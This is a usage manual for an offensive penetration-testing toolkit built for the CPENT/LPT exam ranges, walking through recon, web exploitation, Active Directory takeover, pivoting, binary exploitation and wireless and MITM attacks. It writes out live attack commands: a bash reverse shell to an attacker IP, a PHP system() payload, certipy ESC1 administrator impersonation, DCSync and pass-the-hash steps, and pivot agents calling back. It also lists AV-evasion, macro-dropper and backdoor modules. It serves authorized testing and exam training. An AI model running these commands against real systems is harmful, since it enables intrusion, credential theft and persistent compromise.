# CPENT & LPT (Master) Comprehensive Operational Handbook & Usage Manual

---

## 📑 Master Table of Contents
1. [Introduction & Toolkit Architecture](#1-introduction--toolkit-architecture)
2. [Quick-Start & Environment Setup](#2-quick-start--environment-setup)
3. [Master Orchestrator (`cpent.sh`) CLI Reference](#3-master-orchestrator-cpentsh-cli-reference)
4. [Range 1: Initial Access, Recon & OSINT](#4-range-1-initial-access-recon--osint)
5. [Range 2: Advanced Web Application Exploitation](#5-range-2-advanced-web-application-exploitation)
6. [Range 3: Active Directory Domain Dominance](#6-range-3-active-directory-domain-dominance)
7. [Range 4: Multi-Hop Pivoting & Tunneling (Double/Triple Pivot)](#7-range-4-multi-hop-pivoting--tunneling-doubletriple-pivot)
8. [Range 5: Binary Exploitation, BOF & ROP](#8-range-5-binary-exploitation-bof--rop)
9. [Range 6: IoT, Firmware & SCADA / Industrial Control Systems](#9-range-6-iot-firmware--scada--industrial-control-systems)
10. [Range 7: Network, MITM & Wireless Security](#10-range-7-network-mitm--wireless-security)
11. [Post-Exploitation, Privilege Escalation & Persistence](#11-post-exploitation-privilege-escalation--persistence)
12. [Evidence Management, Proof Collection & Reporting](#12-evidence-management-proof-collection--reporting)
13. [Exam Day Strategy & Time-Management Playbook](#13-exam-day-strategy--time-management-playbook)
14. [Full Module Quick-Reference Table (103 Modules)](#14-full-module-quick-reference-table-103-modules)

---

## 1. Introduction & Toolkit Architecture

The **CPENT Automatic Toolkit** is an end-to-end attack automation and penetration testing framework built specifically for the **EC-Council Certified Penetration Testing Professional (CPENT)** and **Licensed Penetration Tester (LPT Master)** exams, as well as enterprise red team operations.

```
c:\project\scripts\
├── cpent.sh                           # Central command dispatcher & engine
├── install_deps.sh                    # Automated dependency & binary installer
├── validate_toolkit.sh                # Test runner & syntax verification suite
├── README.md                          # Repository summary & catalog
├── USAGE_MANUAL.md                    # THIS complete operational manual
└── modules/
    ├── ad/                            # Active Directory, Kerberos, ADCS, Shadow Credentials
    ├── web/                           # Web application vulnerabilities & API testing (39 modules)
    ├── exploits/                      # Payloads, AV evasion, password spraying, post-ex
    ├── privesc/                       # Linux/Windows privilege escalation & container escapes
    ├── network/                       # Pivoting (Ligolo/Chisel), Coercion, MITM, Wireless, IPv6
    ├── iot/                           # IoT device discovery, firmware unpacking, SCADA/OT
    ├── binary/                        # Buffer overflow, shellcode generation, ROP / ret2libc
    └── reporting/                     # Evidence gathering, screenshotting, network mapping
```

---

## 2. Quick-Start & Environment Setup

### 2.1 Dependency Installation (Kali Linux / Debian)
Before launching an assessment or starting the exam, execute the dependency installer:

```bash
# 1. Audit missing packages and dependencies
./install_deps.sh check

# 2. Install all missing Kali tools and download compiled binaries
sudo ./install_deps.sh install

# 3. Only download standalone privesc binaries (LinPEAS, WinPEAS, GodPotato, PwnKit, pspy64)
./install_deps.sh download
```

### 2.2 Verifying Integrity
Verify that all 103 modules are intact and have zero bash syntax errors:
```bash
./validate_toolkit.sh .
```

---

## 3. Master Orchestrator (`cpent.sh`) CLI Reference

`cpent.sh` is the central CLI controller. You can run automated full sweeps or target individual attack vectors.

### Syntax
```bash
./cpent.sh <TARGET_IP_OR_HOSTNAME> [MODE] [OPTIONS]
```

### Supported Modes

| Mode Command | Target Type | Action Performed |
|---|---|---|
| `./cpent.sh 10.10.10.10` | Single IP | **Full Scan**: TCP discovery + parallel UDP + dynamic service probing + vuln scan + report |
| `./cpent.sh 10.10.10.10 recon` | Single IP | Port discovery (TCP + UDP) only; creates `02_nmap/open_tcp_ports.txt` |
| `./cpent.sh 10.10.10.10 enum` | Single IP | Executes deep service enumeration against existing nmap port data |
| `./cpent.sh 10.10.10.10 web` | Single IP / Web | Dedicated web discovery, CMS fingerprinting, directory busting, header checks |
| `./cpent.sh 10.10.10.10 ad` | Domain Controller | Active Directory enumeration (LDAP, Kerberos, SMB, User Enum, RPC) |
| `./cpent.sh 10.10.10.10 iot` | Embedded Device | Scans for IoT & OT protocols (MQTT, CoAP, UPnP, RTSP, Modbus, Siemens S7) |
| `./cpent.sh 10.10.10.10 vuln` | Single IP | Runs Nmap Vuln NSE scripts and queries Searchsploit for open versions |
| `./cpent.sh example.com osint` | Domain / Host | Passive OSINT (WHOIS, DNS, crt.sh subdomains, Shodan, Wayback, Google Dorks) |
| `./cpent.sh x map` | Output folder | Parses all target scan outputs into an ASCII network topology diagram |
| `./cpent.sh 10.10.10.10 exam 48` | Exam session | Starts 48-hour exam countdown, checklist, and automated 10-minute backup daemon |
| `./cpent.sh 10.10.10.10 spray ssh`| Target Service | Safe, lockout-aware password spray against SSH, SMB, RDP, WinRM, FTP |
| `./cpent.sh wlan0 wireless` | Interface | Wireless auditing suite (WPA2 capture, PMKID, WPS Pixie Dust, evil twin) |
| `./cpent.sh eth0 mitm` | Interface | MITM attacks: Responder LLMNR poisoning, NTLM relay (`ntlmrelayx`), ARP spoofing |
| `./cpent.sh eth0 ipv6` | Interface | IPv6 neighbor discovery, sweep, and unfiltered link-local pivot probing |
| `./cpent.sh x docker` | Target host | Container & Docker escape audit: socket exposure, privileged mounts, cgroups |
| `./cpent.sh hashes.txt hash` | File / String | Hash identification and auto-cracking with Hashcat and John the Ripper |
| `./cpent.sh x privesc` | Local host | Outputs complete Linux & Windows privilege escalation cheatsheets |
| `./cpent.sh x persist` | Local host | Persistence reference and interactive Linux backdoor installer |
| `./cpent.sh x pivot` | Reference | Pivoting & port forwarding reference guide |
| `./cpent.sh x cheat` | Reference | Master CPENT exam cheatsheet across all 5 challenge ranges |
| `./cpent.sh x cleanup` | Reference | Post-engagement trace removal and cleanup checklist |
| `./cpent.sh x ai [section]` | Reference | AI-assisted pentesting prompt templates & governance checklist |
| `./cpent.sh x perimeter [section]` | Reference | Firewall/IDS evasion + router/switch security reference |
| `./cpent.sh x adrecon [section]` | Reference | ADRecon/PowerView AD enumeration command reference |
| `./cpent.sh <IP> roe [name]` | Target dir | Generates a Rules of Engagement draft + scope-creep checklist |

---

## 4. Range 1: Initial Access, Recon & OSINT

### 4.1 Automated Port Scanning & Enumeration
When you receive your target scope:
```bash
# Launch a full scan (runs TCP full-range and backgrounds UDP scan)
./cpent.sh 192.168.181.62 full
```
If the target looks like a domain name rather than a bare IP (e.g.
`./cpent.sh nexus.htb full`), the recon phase automatically also runs
`enum_subdomains.sh` (active DNS brute-force) and `web_subdomains.sh`
(passive crt.sh/amass) - no separate invocation needed.

All outputs are structured into:
- `output/<TARGET>/01_recon/`: Initial host discovery
- `output/<TARGET>/02_nmap/`: TCP & UDP Nmap logs, `open_tcp_ports.txt`
- `output/<TARGET>/03_web/`: Web application logs and CMS discoveries
- `output/<TARGET>/04_services/`: Database, SSH, FTP, and SMB enumeration
- `output/<TARGET>/SUMMARY.txt`: Executive host overview and next steps

### 4.2 Passive OSINT Gathering
For external domain scopes or host intelligence:
```bash
./modules/recon/osint.sh targetdomain.com ./output/osint_data
```

### 4.3 Custom Target Wordlist Builder
Create target-tailored wordlists using website scraping, company mutations, and seasonal corporate patterns:
```bash
./modules/recon/custom_wordlist.sh http://targetdomain.com ./output/wordlists
```

---

## 5. Range 2: Advanced Web Application Exploitation

The toolkit contains **39 specialized web modules** covering modern and legacy web vulnerabilities.

```
                              ┌─────────────────────────┐
                              │ Web Application Target  │
                              └────────────┬────────────┘
                                           │
         ┌──────────────────┬──────────────┴─────────────┬──────────────────┐
         ▼                  ▼                            ▼                  ▼
┌────────────────┐ ┌────────────────┐           ┌────────────────┐ ┌────────────────┐
│  Discovery &   │ │ Injection &    │           │ Application    │ │ Advanced & API │
│  Fuzzing       │ │ Logic Flaws    │           │ Specific       │ │ Flaws          │
├────────────────┤ ├────────────────┤           ├────────────────┤ ├────────────────┤
│ • web_fuzzer   │ │ • sqli_helper  │           │ • wp_attack    │ │ • graphql_test │
│ • cms_detect   │ │ • nosqli_test  │           │ • jwt_helper   │ │ • api_security │
│ • auth_bypass  │ │ • cmdi_tester  │           │ • upload_test  │ │ • cache_poison │
│ • idor_tester  │ │ • lfi_tester   │           │ • ssti_tester  │ │ • proto_pollut │
└────────────────┘ └────────────────┘           └────────────────┘ └────────────────┘
```

### 5.1 Smart Web Fuzzing & CMS Identification
```bash
# Auto-detect CMS and fuzz directories, files, vhosts, and parameters
./modules/web/web_fuzzer.sh http://10.10.10.10 all ./output/fuzz_results

# Fingerprint WordPress, Joomla, Drupal, Tomcat, Jenkins, phpMyAdmin
./modules/web/cms_detect.sh http://10.10.10.10 ./output/cms_info
```

### 5.2 LFI / Path Traversal & Log Poisoning
```bash
# Probe 60+ LFI payloads, PHP filter wrappers, and base64 encoders
./modules/web/lfi_tester.sh "http://10.10.10.10/view.php?page=FUZZ" ./output/lfi_out

# RCE via PHP filter wrapper:
# php://filter/convert.base64-encode/resource=index.php
# php://input (with POST: <?php system('id'); ?>)
```

### 5.3 OS Command Injection (Direct & Blind)
```bash
# Test direct reflection and blind time-based (5-second sleep) injection
./modules/web/cmdi_tester.sh "http://10.10.10.10/tools/ping.php?host=FUZZ" GET ./output/cmdi
```

### 5.4 SSRF & Cloud Metadata Extraction
```bash
# Test AWS metadata (169.254.169.254), internal Redis, Elasticsearch, and OOB callbacks
./modules/web/ssrf_tester.sh "http://10.10.10.10/fetch?url=SSRF" 192.168.45.178 ./output/ssrf
```

### 5.5 Server-Side Template Injection (SSTI)
```bash
# Audit for Jinja2 (Flask), Twig (PHP), Smarty, and Freemarker RCE
./modules/web/ssti_tester.sh "http://10.10.10.10/profile?name=SSTI" ./output/ssti
```

### 5.6 Insecure Deserialization
```bash
# Generate payloads for Python Pickle, PHP (PHPGGC), Java (ysoserial), Node.js, and .NET
./modules/web/deserialization_helper.sh python "bash -i >& /dev/tcp/192.168.45.178/4444 0>&1"
./modules/web/deserialization_helper.sh java "whoami"
```

### 5.7 GraphQL Introspection & Security Audit
```bash
# Extract full GraphQL schema JSON and test for query batching rate-limit bypasses
./modules/web/graphql_tester.sh http://10.10.10.10 ./output/graphql
```

### 5.8 NoSQL & MongoDB Injection
```bash
# Test JSON $ne, $gt, and $regex authentication bypasses & blind data extraction
./modules/web/nosqli_tester.sh http://10.10.10.10/login username
```

### 5.9 Business Logic, Session Management & API Rate-Limiting
```bash
# Session cookie flag/entropy audit, rate-limit probe, workflow-tampering check, and a
# manual business-logic checklist (workflow skipping, race conditions, trust boundaries)
./modules/web/business_logic_tester.sh "http://10.10.10.10/api/checkout" "Cookie: session=abc123" 40
```

---

## 6. Range 3: Active Directory Domain Dominance

Active Directory carries over **40% of the CPENT scoring weight**. The toolkit automates the full domain attack kill chain:

```
[1. User Enum] ──► [2. AS-REP / Kerberoast] ──► [3. Crack Hashes] ──► [4. ADCS / ESC Attacks]
                                                                               │
[7. Domain Admin / Enterprise Admin] ◄── [6. DCSync / Golden Ticket] ◄── [5. Coercion / Shadow Creds]
```

### 6.1 Automated Full AD Attack Chain
Run the complete 8-phase attack against a Domain Controller:
```bash
./modules/ad/ad_full_attack.sh 10.10.10.5 corp.local lowuser 'Password123' ./output/ad_chain
```
*Phases executed:*
1. Anonymous LDAP / RPC user enumeration
2. AS-REP Roasting (`impacket-GetNPUsers`)
3. Kerberoasting (`impacket-GetUserSPNs`)
4. BloodHound data collection (`bloodhound-python`)
5. Certificate Services vulnerability audit (`certipy`)
6. Password spraying against domain users
7. DCSync domain hash extraction (`impacket-secretsdump`)
8. Pass-The-Hash / Pass-The-Ticket execution

### 6.2 AD Certificate Services (ADCS) Exploitation
```bash
# 1. Audit vulnerable templates (ESC1 through ESC13)
./modules/ad/adcs_audit.sh 10.10.10.5 corp.local lowuser 'Password123'

# 2. Exploit ESC1 (Enrollee supplies SAN) to impersonate Domain Administrator:
certipy req -u user@corp.local -p 'Pass123' -ca 'CORP-CA' -template 'VulnTemplate' -upn Administrator@corp.local -dc-ip 10.10.10.5
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.5
```

### 6.3 Shadow Credentials (`msDS-KeyCredentialLink`)
When you have write permissions over a user or computer object:
```bash
# Inject shadow credential into DC computer account and extract NT hash:
./modules/ad/ad_shadow_credentials.sh 10.10.10.5 corp.local 'DC01$' lowuser 'Pass123'
```

### 6.4 Windows Authentication Coercion
Coerce authentication from Domain Controllers / file servers for NTLM relaying:
```bash
# PetitPotam, PrinterBug, ShadowCoerce, DFSCoerce:
./modules/network/coercion_helper.sh 10.10.10.5 192.168.45.178 corp.local lowuser 'Pass123'
```

### 6.5 ADRecon & PowerView (Low-Privilege AD Enumeration)
```bash
# ADRecon full-domain snapshot commands, PowerView ACL/delegation-abuse queries,
# and Kali-only equivalents (impacket/bloodhound-python/ldapdomaindump) when no
# PowerShell foothold is available:
./modules/ad/adrecon_powerview_helper.sh all
```

---

## 7. Range 4: Multi-Hop Pivoting & Tunneling (Double/Triple Pivot)

CPENT requires routing scans and exploits through multiple nested network boundaries.

```
┌──────────────┐         ┌─────────────────────────┐         ┌─────────────────────────┐         ┌─────────────────┐
│ Kali Linux   │ ──────► │ Compromised Pivot 1     │ ──────► │ Compromised Pivot 2     │ ──────► │ Internal Target │
│ 192.168.45.X │         │ 192.168.181.X / 10.10.X │         │ 10.10.10.X / 172.16.X   │         │ 172.16.20.50    │
└──────────────┘         └─────────────────────────┘         └─────────────────────────┘         └─────────────────┘
```

### 7.1 Method A: Ligolo-ng Layer-3 TUN Pivoting (Recommended)
Ligolo-ng creates a real network interface on Kali. **No Proxychains required; raw Nmap SYN scans work directly.**

```bash
# Step 1: Generate setup commands
./modules/network/ligolo_helper.sh 192.168.45.178 172.16.20.0/24

# Step 2: On Kali (Root):
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
sudo ip route add 172.16.20.0/24 dev ligolo
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# Step 3: On Pivot Host:
# Windows: C:\Temp\agent.exe -connect 192.168.45.178:11601 -ignore-cert
# Linux:   /tmp/agent -connect 192.168.45.178:11601 -ignore-cert &

# Step 4: In ligolo-proxy console:
# ligolo-ng » session (select 1)
# ligolo-ng » start

# Step 5: Directly scan the internal network!
nmap -sS -Pn -p 22,80,445,3389 172.16.20.50
```

### 7.2 Method B: Chisel SOCKS5 Proxy Mode
```bash
# Step 1: On Kali (Server):
chisel server -p 8000 --reverse

# Step 2: On Pivot Host (Client):
./chisel client 192.168.45.178:8000 R:socks

# Step 3: Run cpent.sh through the proxy:
./cpent.sh 172.16.20.50 full --proxy 127.0.0.1:1080
```

### 7.3 Method C: Automated Port Forwarding Wizard
```bash
# Interactive wizard generating SSH, Chisel, Socat, and Netsh commands
./modules/network/port_forward_auto.sh
```

---

## 8. Range 5: Binary Exploitation, BOF & ROP

### 8.0 Fuzzing Methodology
```bash
# Python socket fuzzer template, boofuzz block-based session, SPIKE, and AFL++ commands
# for finding the crash before offset/badchar work begins:
./modules/binary/bof_helper.sh fuzz
```

### 8.1 32-Bit Buffer Overflow Workflow
```bash
# Interactive assistant guiding offset discovery, bad character checks, and shellcode jump
./modules/binary/bof_helper.sh
```
*Standard 5-Step Process:*
1. **Fuzzing**: Determine crash size
2. **Offset Discovery**: `msf-pattern_create -l <SIZE>` → `msf-pattern_offset -q <EIP>`
3. **Bad Character Audit**: Send `\x01` through `\xff` and compare in Immunity/x64dbg
4. **Find JMP ESP**: `!mona jmp -r esp -cpb "\x00..."`
5. **Payload Generation**:
   ```bash
   ./modules/binary/shellcode_gen.sh 192.168.45.178 4444 x86 "\x00\x0a\x0d" python
   ```

### 8.2 64-Bit ROP Chain & Ret2libc Builder
```bash
# Analyze ELF mitigations, harvest ROP gadgets, and generate pwntools ret2libc script
./modules/binary/rop_builder.sh ./target_elf x64 ./output/rop
```

---

## 9. Range 6: IoT, Firmware & SCADA / Industrial Control Systems

### 9.1 SCADA & OT Protocol Scanning
```bash
# Safely scans Modbus (502), Siemens S7 (102), BACnet (47808), EtherNet/IP (44818), DNP3 (20000)
./modules/iot/scada_enum.sh 10.10.10.10 ./output/scada_scan
```

### 9.2 IoT Device & Smart Protocol Enumeration
```bash
# Scan for MQTT brokers (1883), UPnP (1900), CoAP (5683), RTSP video streams (554)
./modules/iot/iot_enum.sh 10.10.10.10 ./output/iot_scan
```

### 9.3 Firmware Analysis & Reverse Engineering
```bash
# Automated Binwalk extraction, private key search, and shadow hash harvesting:
./modules/iot/firmware_analysis.sh ./firmware.bin ./output/firmware_extracted
```

---

## 10. Range 7: Network, MITM & Wireless Security

### 10.1 MITM & NTLM Credential Capture
```bash
# 1. LLMNR / NBT-NS Poisoning with Responder
sudo ./modules/network/mitm_helper.sh eth0 responder

# 2. NTLM Relay to targets without SMB Signing
sudo ./modules/network/mitm_helper.sh eth0 relay

# 3. Full interactive Bettercap suite
sudo ./modules/network/mitm_helper.sh eth0 bettercap
```

### 10.2 Wireless Penetration Testing
```bash
# 1. Discover networks (airodump-ng / wash):
./modules/network/wireless_enum.sh wlan0 scan

# 2. Capture WPA2 handshake with automated deauth:
./modules/network/wireless_enum.sh wlan0 capture <BSSID> <CHANNEL>

# 3. Clientless PMKID capture:
./modules/network/wireless_enum.sh wlan0 pmkid

# 4. WPS Pixie Dust attack:
./modules/network/wireless_enum.sh wlan0 wps
```

### 10.3 IPv6 Network Probing
```bash
# Scan link-local multicast & discover unfiltered IPv6 hosts:
./modules/network/ipv6_enum.sh eth0
```

### 10.4 Perimeter Defense Evasion (Firewall / IDS / Router / Switch)
```bash
# Firewall rule inference & bypass, IDS/IPS evasion (decoys, timing, idle scan),
# router security (SNMP, FHRP/HSRP/VRRP spoofing), switch security (VLAN hopping,
# DTP/STP abuse, CAM overflow) — covers all 4 subtopics of CPENT blueprint Domain 4:
./modules/network/perimeter_evasion.sh all
```

---

## 11. Post-Exploitation, Privilege Escalation & Persistence

### 11.1 Instant Post-Exploitation Situational Awareness
Immediately upon obtaining an interactive shell on any target, run:
```bash
# On Linux:
./modules/exploits/postex_enum.sh

# Or paste this instant Linux one-liner into the shell:
id; whoami; hostname; ip addr show; ss -tlnp; sudo -l; find / -perm -4000 -type f 2>/dev/null | head -20; find / -name proof.txt -o -name local.txt 2>/dev/null | xargs -r cat 2>/dev/null

# On Windows:
whoami & whoami /priv & ipconfig /all & netstat -ano | findstr LISTEN & type C:\Users\Administrator\Desktop\proof.txt 2>nul & type C:\Users\*\Desktop\proof.txt 2>nul
```

### 11.2 Privilege Escalation Triage
```bash
# Linux / Windows exploit correlation:
./modules/exploits/exploit_suggester.sh linux
./modules/exploits/exploit_suggester.sh windows

# Token impersonation on Windows (SeImpersonatePrivilege):
# GodPotato.exe -cmd "cmd /c whoami"
```

### 11.3 Real-Time Cron & Process Monitoring
```bash
# Monitor hidden cron jobs and transient processes via /proc inspection:
./modules/privesc/cron_monitor.sh 60
```

### 11.4 Container & Docker Escape
```bash
# Audit for Docker socket exposure, privileged mounts, and cgroup escape:
./modules/privesc/docker_escape.sh check
./modules/privesc/docker_escape.sh all
```

---

## 12. Evidence Management, Proof Collection & Reporting

### 12.1 Automated Proof & Flag Collector
Never lose points due to missing flag timestamps or screenshots:
```bash
# Automatically finds proof.txt / local.txt, takes screenshots, and builds exam ZIP:
./modules/reporting/proof_collector.sh 10.10.10.10 ./output/10.10.10.10
```

### 12.2 ASCII Network Topology Map
```bash
# Reads all scanned output folders and draws the multi-subnet pivot map:
./cpent.sh x map
```

### 12.3 Automated Web Service Screenshots
```bash
# Screenshots all HTTP/HTTPS endpoints discovered in nmap scans:
./modules/reporting/web_screenshot.sh ./output
```

### 12.4 Rules of Engagement & Scope-Creep Template
```bash
# Generates a fillable ROE draft (RFP elements, permitted techniques, legal/regulatory
# notes, post-engagement obligations) and a scope-creep escalation checklist:
./modules/reporting/roe_template.sh ./output/10.10.10.10 "Client Engagement Name"
```

### 12.5 AI-Assisted Testing & Reporting
```bash
# Copy-paste LLM prompt templates for recon triage, AD attack-path reasoning,
# web/API analysis, binary/fuzzing crash triage, and report drafting — plus a
# data-handling risk/governance checklist (never paste live creds/hostnames into
# a hosted model without engagement authorization):
./modules/recon/ai_pentest_helper.sh all
```

---

## 13. Exam Day Strategy & Time-Management Playbook

### Phase 1: Exam Initiation (Minute 0–15)
1. Connect to CPENT VPN and verify connectivity (`ip a show tun0`).
2. Run `./install_deps.sh check` to confirm tool dependencies.
3. Draft the Rules of Engagement / confirm scope: `./modules/reporting/roe_template.sh ./output/<IP> "Exam Range"`.
4. Start the exam monitor daemon:
   ```bash
   ./cpent.sh 192.168.181.62 exam 48
   ```

### Phase 2: Perimeter Discovery & Foothold (Hour 1–6)
1. Run `./cpent.sh <TARGET_IP> full` on all initial IPs.
2. Check for web applications → `./modules/web/web_fuzzer.sh http://<IP> all`.
3. Check for easy wins: default creds (`./modules/web/auth_bypass.sh`), anonymous FTP, SMB null sessions.
4. Catch reverse shells using `./modules/exploits/reverse_shell_gen.sh`.
5. Capture `proof.txt` immediately: `./modules/reporting/proof_collector.sh <IP> ./output/<IP>`.

### Phase 3: Lateral Movement & Pivoting (Hour 7–18)
1. Check compromised host for second network interface (`ip a` or `ipconfig`).
2. Set up **Ligolo-ng** tunnel (`./modules/network/ligolo_helper.sh`).
3. Scan internal subnet through tunnel: `nmap -sS -Pn <INTERNAL_SUBNET>/24`.
4. Generate network topology map: `./cpent.sh x map`.

### Phase 4: Active Directory Forest Takeover (Hour 19–30)
1. Run `./modules/ad/ad_full_attack.sh <DC_IP> <DOMAIN> <USER> <PASS>`.
2. Extract certificate templates (`./modules/ad/adcs_audit.sh`).
3. Perform DCSync to dump all domain NT hashes.
4. Access remaining domain machines via Pass-The-Hash (`evil-winrm -H <HASH>`).

### Phase 5: Specialized Ranges: BOF, IoT & SCADA (Hour 31–42)
1. Binary challenge: Run `./modules/binary/bof_helper.sh`.
2. SCADA range: Run `./modules/iot/scada_enum.sh <PLC_IP>`.
3. Wireless / Firmware: Use `wireless_enum.sh` and `firmware_analysis.sh`.

### Phase 6: Proof Audit & Submission (Hour 43–48)
1. Verify every compromised host has its `proof_*.zip` in `output/`.
2. Review findings table in `output/` for the final report.
3. Generate final report draft: `./modules/reporting/final_report.sh ./output`.

---

## 14. Full Module Quick-Reference Table (103 Modules)

| Category | Script Path | Primary Function |
|---|---|---|
| **Core** | [`cpent.sh`](file:///c:/project/scripts/cpent.sh) | Central CLI orchestrator and workflow dispatcher |
| **Core** | [`install_deps.sh`](file:///c:/project/scripts/install_deps.sh) | Automated tool, library, and binary dependency installer |
| **Core** | [`validate_toolkit.sh`](file:///c:/project/scripts/validate_toolkit.sh) | 103-module syntax and integrity verification test suite |
| **Active Directory** | `modules/ad/ad_full_attack.sh` | Automated 8-phase Active Directory exploitation chain |
| **Active Directory** | `modules/ad/adrecon_powerview_helper.sh` | ADRecon full-domain snapshot & PowerView ACL/delegation query reference |
| **Active Directory** | `modules/ad/adcs_audit.sh` | AD Certificate Services audit & exploitation (Certipy / ESC1-ESC13) |
| **Active Directory** | `modules/ad/ad_shadow_credentials.sh` | Shadow Credentials injection via PyWhiskey & PKINITtools |
| **Active Directory** | `modules/ad/ad_attack_helper.sh` | Interactive Kerberoast, AS-REP roast, and DCSync wizard |
| **Active Directory** | `modules/ad/bloodhound_helper.sh` | BloodHound data ingestion and Cypher query generator |
| **Active Directory** | `modules/ad/ad_recon.sh` | Anonymous LDAP, RPC, and Kerberos domain reconnaissance |
| **Active Directory** | `modules/ad/ad_users_groups.sh` | Domain user, group, and privilege enumeration |
| **Active Directory** | `modules/ad/ad_spn_audit.sh` | Service Principal Name (SPN) extraction for Kerberoasting |
| **Active Directory** | `modules/ad/ad_delegation_audit.sh`| Unconstrained, Constrained, and RBCD delegation audit |
| **Active Directory** | `modules/ad/ad_gpo_audit.sh` | Group Policy Object vulnerability and permission audit |
| **Active Directory** | `modules/ad/ad_attack_surface.sh` | Domain-wide attack surface matrix compiler |
| **Web** | `modules/web/web_fuzzer.sh` | Smart fuzzer with auto-wordlist selection (dirs/vhosts/params/api) |
| **Web** | `modules/web/cms_detect.sh` | Multi-CMS detection (WordPress, Joomla, Drupal, Tomcat, Jenkins) |
| **Web** | `modules/web/sqli_helper.sh` | SQL injection automation, tamper scripts, and sqlmap helper |
| **Web** | `modules/web/nosqli_tester.sh` | NoSQL injection fuzzer ($ne, $regex, blind extraction script) |
| **Web** | `modules/web/lfi_tester.sh` | 60+ LFI/RFI payloads, PHP filter wrappers, and log poisoning |
| **Web** | `modules/web/cmdi_tester.sh` | OS Command injection tester (direct reflection & blind time delays) |
| **Web** | `modules/web/ssrf_tester.sh` | SSRF tester (AWS metadata, localhost services, protocol smuggling) |
| **Web** | `modules/web/ssti_tester.sh` | Server-Side Template Injection (Jinja2, Twig, Smarty, Freemarker) |
| **Web** | `modules/web/xxe_tester.sh` | XML External Entity injection (file read, SSRF, blind OOB DTD) |
| **Web** | `modules/web/upload_tester.sh` | File upload bypass (MIME spoofing, polyglot GIFs, double ext) |
| **Web** | `modules/web/jwt_helper.sh` | JWT header decoding, `alg: none` testing, HMAC secret cracking |
| **Web** | `modules/web/auth_bypass.sh` | SQLi login bypass and 25+ default credentials reference |
| **Web** | `modules/web/deserialization_helper.sh` | Deserialization payloads (Pickle, PHP object, Java ysoserial, Node, .NET) |
| **Web** | `modules/web/graphql_tester.sh` | GraphQL schema introspection dump and batching rate-limit tester |
| **Web** | `modules/web/idor_tester.sh` | IDOR / BOLA parameter fuzzing and HTTP method tampering |
| **Web** | `modules/web/cache_poison_tester.sh` | Web cache poisoning & deception diagnostic (unkeyed headers) |
| **Web** | `modules/web/prototype_pollution.sh` | Prototype pollution audit + Node.js RCE gadget reference |
| **Web** | `modules/web/api_security_audit.sh` | REST, OpenAPI, Swagger, SOAP WSDL & Actuator doc extractor |
| **Web** | `modules/web/oauth_tester.sh` | OAuth 2.0 & OpenID Connect auditor (redirect_uri bypass, CSRF) |
| **Web** | `modules/web/wordpress_attack.sh` | WordPress user enumeration, plugin exploit search, and brute-force |
| **Web** | `modules/web/web_cors.sh` | Cross-Origin Resource Sharing (CORS) misconfiguration tester |
| **Web** | `modules/web/web_nikto.sh` | Nikto web vulnerability scanner wrapper |
| **Web** | `modules/web/web_nuclei.sh` | Nuclei template vulnerability scanner wrapper |
| **Web** | `modules/web/web_js.sh` | JavaScript file extractor, endpoint parser, and secret finder |
| **Web** | `modules/web/web_headers.sh` | HTTP security header analysis and cookie flag auditor |
| **Web** | `modules/web/web_crawl.sh` | Web spider and link discovery crawler |
| **Web** | `modules/web/web_api.sh` | API endpoint discovery and brute-forcer |
| **Web** | `modules/web/business_logic_tester.sh` | Session cookie/entropy audit, API rate-limit probe & business-logic checklist |
| **Pivoting & Network** | `modules/network/ligolo_helper.sh` | Ligolo-ng modern TUN-interface pivoting wizard |
| **Pivoting & Network** | `modules/network/perimeter_evasion.sh` | Firewall/IDS evasion + router/switch security eval (VLAN hop, STP, FHRP spoof) |
| **Pivoting & Network** | `modules/network/port_forward_auto.sh`| Interactive SSH, Chisel, Socat, and Netsh command generator |
| **Pivoting & Network** | `modules/network/chisel_helper.sh` | Chisel client/server reverse SOCKS5 proxy setup helper |
| **Pivoting & Network** | `modules/network/coercion_helper.sh` | Auth coercion engine (PetitPotam, PrinterBug, ShadowCoerce) |
| **Pivoting & Network** | `modules/network/mitm_helper.sh` | Responder, NTLM relay, ARP spoofing, and Bettercap setup |
| **Pivoting & Network** | `modules/network/wireless_enum.sh` | Wireless assessment (WPA2 capture, PMKID, WPS Pixie Dust) |
| **Pivoting & Network** | `modules/network/ipv6_enum.sh` | IPv6 neighbor discovery, router advertisement, and sweep |
| **Pivoting & Network** | `modules/network/proxychains_helper.sh`| Proxychains configuration and syntax helper |
| **Pivoting & Network** | `modules/network/ssh_forward_helper.sh`| SSH local, remote, and dynamic port forward generator |
| **Pivoting & Network** | `modules/network/route_enum.sh` | Routing table and network interface discovery |
| **Pivoting & Network** | `modules/network/internal_host_discovery.sh`| Ping sweep and ARP host discovery for internal subnets |
| **Pivoting & Network** | `modules/network/internal_service_discovery.sh`| Fast port scanner for internal pivoted subnets |
| **IoT, OT & SCADA** | `modules/iot/scada_enum.sh` | OT/ICS & SCADA scanner (Modbus, Siemens S7, BACnet, EtherNet/IP) |
| **IoT, OT & SCADA** | `modules/iot/iot_enum.sh` | IoT smart device scanner (MQTT, UPnP, CoAP, RTSP) |
| **IoT, OT & SCADA** | `modules/iot/firmware_analysis.sh` | Binwalk firmware unpacking, hash cracking, and secret extractor |
| **Binary Exploitation**| `modules/binary/bof_helper.sh` | Fuzzing methodology (boofuzz/SPIKE/AFL++) + 5-step BOF workflow & mona.py assistant |
| **Binary Exploitation**| `modules/binary/shellcode_gen.sh` | Architecture-specific bad-character-free shellcode generator |
| **Binary Exploitation**| `modules/binary/rop_builder.sh` | ROP chain builder, gadget harvester, and ret2libc pwntools script |
| **Exploits & Payloads**| `modules/exploits/reverse_shell_gen.sh`| Multi-language reverse shell generator + TTY upgrade cheatsheet |
| **Exploits & Payloads**| `modules/exploits/av_evasion.sh` | Obfuscated payloads, AMSI bypass templates, PyInstaller droppers |
| **Exploits & Payloads**| `modules/exploits/password_spray.sh` | Lockout-aware password spraying (SSH, SMB, RDP, WinRM, FTP) |
| **Exploits & Payloads**| `modules/exploits/postex_enum.sh` | Instant situational awareness dump and copy-paste one-liners |
| **Exploits & Payloads**| `modules/exploits/msf_helper.sh` | Metasploit module finder and launch command builder |
| **Exploits & Payloads**| `modules/exploits/exploit_suggester.sh`| Linux & Windows kernel exploit correlator |
| **Exploits & Payloads**| `modules/exploits/macro_payload.sh` | Office VBA macro and HTA payload generator |
| **Exploits & Payloads**| `modules/exploits/file_transfer.sh` | HTTP, SMB, FTP, Certutil, PowerShell file transfer commands |
| **Exploits & Payloads**| `modules/exploits/payload_helper.sh` | Msfvenom payload cheat sheet across all OS platforms |
